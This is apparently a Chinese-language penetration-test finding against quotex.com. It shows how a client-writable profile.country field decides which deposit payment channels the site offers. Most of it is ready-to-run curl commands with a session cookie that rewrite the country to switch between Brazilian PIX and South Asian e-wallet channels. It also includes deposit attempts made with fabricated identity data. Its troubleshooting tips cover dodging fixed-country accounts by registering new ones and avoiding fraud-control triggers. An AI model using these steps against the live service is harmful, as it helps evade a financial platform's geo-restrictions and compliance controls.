# quotex.com：入金通道族由客户端自报 profile.country 驱动

## 结论
- `/api/v1/finance/depositMethods` 返回的法币（eps）通道族由用户资料里的 `profile.country` 决定。
- 该 `country` 可由客户端在 `POST /api/v1/user/profile` 中直接改写，服务端不校验其与 `country_ip`（出口 IP 归属）或 KYC 证件国别的一致性。
- 因此国别限制（geo-restriction）在"通道配置"这一层是被自报绕过的：同一账号、同一出口 IP、同一会话内可以任意切换 BR / AE / SG / CN / US 等国家的资金通道族。
- 但真正的资金动作另有一道独立闸门（PIX CPF 一致性校验 / 电子钱包白名单），本次未产生任何订单，属 low，不计资金战果。

## 前置条件
1. 自助注册账号，且 `is_fixed_country=false`（`GET /api/v1/user/profile` 回读确认）。
   - 固定国别账号（`is_fixed_country=true`）上写 `country` 会被静默忽略，是阴性对照。
2. `laravel_session` 会话 Cookie。
3. 网络：`/api/v1` 前缀通常不触发 Cloudflare 挑战，纯 curl 可直连；`/en/*` 页面才需要浏览器 TLS 指纹（curl_cffi impersonate=safari17_0）。

## 复现

### 0) 基线：确认自报模型适用
```bash
curl -s 'https://quotex.com/api/v1/user/profile' \
  -H 'Accept: application/json' -H 'X-Requested-With: XMLHttpRequest' -b cj.txt
```
期望关键字段：
```json
{"data":{"object":"UserProfile","id":95764310,"country":"<cur>","country_ip":"AE","is_fixed_country":false}}
```
`country_ip` 是服务端看到的出口 IP 归属；后面证明它与 `country` 完全脱钩。

### 1) country=BR → 巴西 PIX 族
```bash
curl -s -X POST 'https://quotex.com/api/v1/user/profile' -b cj.txt \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'first_name=Carlos&last_name=Silva&birthday=1990-01-01&passport_id=12345678901&address=Rua+Teste+123&country=BR'

curl -s 'https://quotex.com/api/v1/finance/depositMethods' -b cj.txt \
  -H 'Accept: application/json' -H 'X-Requested-With: XMLHttpRequest'
```
回显：
```
200 {"data":{"object":"UserProfile","id":...,"country":"BR","country_name":"Brazil","country_ip":"AE","is_fixed_country":false,...}}
200 {"data":{"eps":[{"method":"sp-br-pix",...}],"crypto":[...20+...],"popular":[...],"lastUsedMethods":[]}}
```

### 2) country=AE → 六种南亚电子钱包族（同会话、同出口 IP）
```bash
# 同样的 POST，只把 country 换成 AE
curl -s 'https://quotex.com/api/v1/finance/depositMethods' -b cj.txt \
  -H 'Accept: application/json' -H 'X-Requested-With: XMLHttpRequest'
```
```
200 data.eps = [
  {"method":"uf-pk-easypaisa"}, {"method":"ik-bd-bkash-p2c"}, {"method":"upi-2"},
  {"method":"uf-in-paytm"},      {"method":"uf-in-phonepe"},   {"method":"ik-bd-nagad-p2c"}
]
```
`country_ip` 仍为 AE —— 说明通道族跟的是 `country` 字段，不是 IP。

### 3) 阴性/边界对照
| country | POST profile | depositMethods |
|---|---|---|
| US | 200，profile.country=US | **403 {"message":"Restricted country"}** |
| SG | 200 | 200，无 eps 族（仅 crypto） |
| CN | 200 | 200，无 eps 族（crypto ~20） |
| 固定国别账号（is_fixed_country=true） | 200，但回读 country 恒为 CN | 不随写入变化 |

US 被服务端真封，直接证明"国别是服务端执行的限制"，而该限制的输入恰恰是客户端可控的 `country`。

### 4) 下单：被独立闸门挡住（本绕过不延伸到资金）
```bash
curl -s -X POST 'https://quotex.com/api/v1/finance/deposits' -b cj.txt \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'method=sp-br-pix&amount=15&email=<acct>&first-name=Carlos&last-name=Silva&cpf=11144477735'
# → 422 {"message":"The given data was invalid.","errors":{"cpf":["The CPF field value is changed"]}}

curl -s -X POST 'https://quotex.com/api/v1/finance/deposits' -b cj.txt \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'method=uf-pk-easypaisa&amount=15&email=<acct>&first-name=Carlos&last-name=Silva'
# → 403 {"message":"Not allowed access to payment"}
```
结论：通道可枚举/可切换，但下单受 CPF 一致性与支付渠道白名单二次校验，未生成订单。

## 判据
- 成立：同一会话、同一出口 IP 下，仅修改 `profile.country` 即令 `depositMethods` 的 eps 通道族整族变化，且 `country_ip` 不变。
- 不算战果：deposit 返回中无订单 id、余额无变动、无链上/法币到账。

## 常见失败原因
- `is_fixed_country=true`：客户端写入被忽略，回读 country 恒为旧值 → 换新注册账号（非受限出口注册）。
- 回显 country 已变但通道族不变 → 前端/网关缓存，重取 `depositMethods` 或换会话。
- 下单 422 `The CPF field value is changed`：服务端对 PIX CPF 做一致性记忆校验，硬编 CPF 无效，别反复重试（风控）。
- 下单 403 `Not allowed access to payment`：该 method 对我方账号/国别不放行，属独立风控，非本绕过可解。
- 整片 403 Restricted country：`country` 落在封禁名单（US 等），改回普通国别。

## 涉及端点
- `POST /api/v1/user/profile`（form-urlencoded，`country` 字段可写）
- `GET  /api/v1/finance/depositMethods`（返回 `data.eps` / `data.crypto` / `data.popular` / `data.lastUsedMethods`）
- `POST /api/v1/finance/deposits`（下单闸门：CPF 校验 422 / 渠道白名单 403）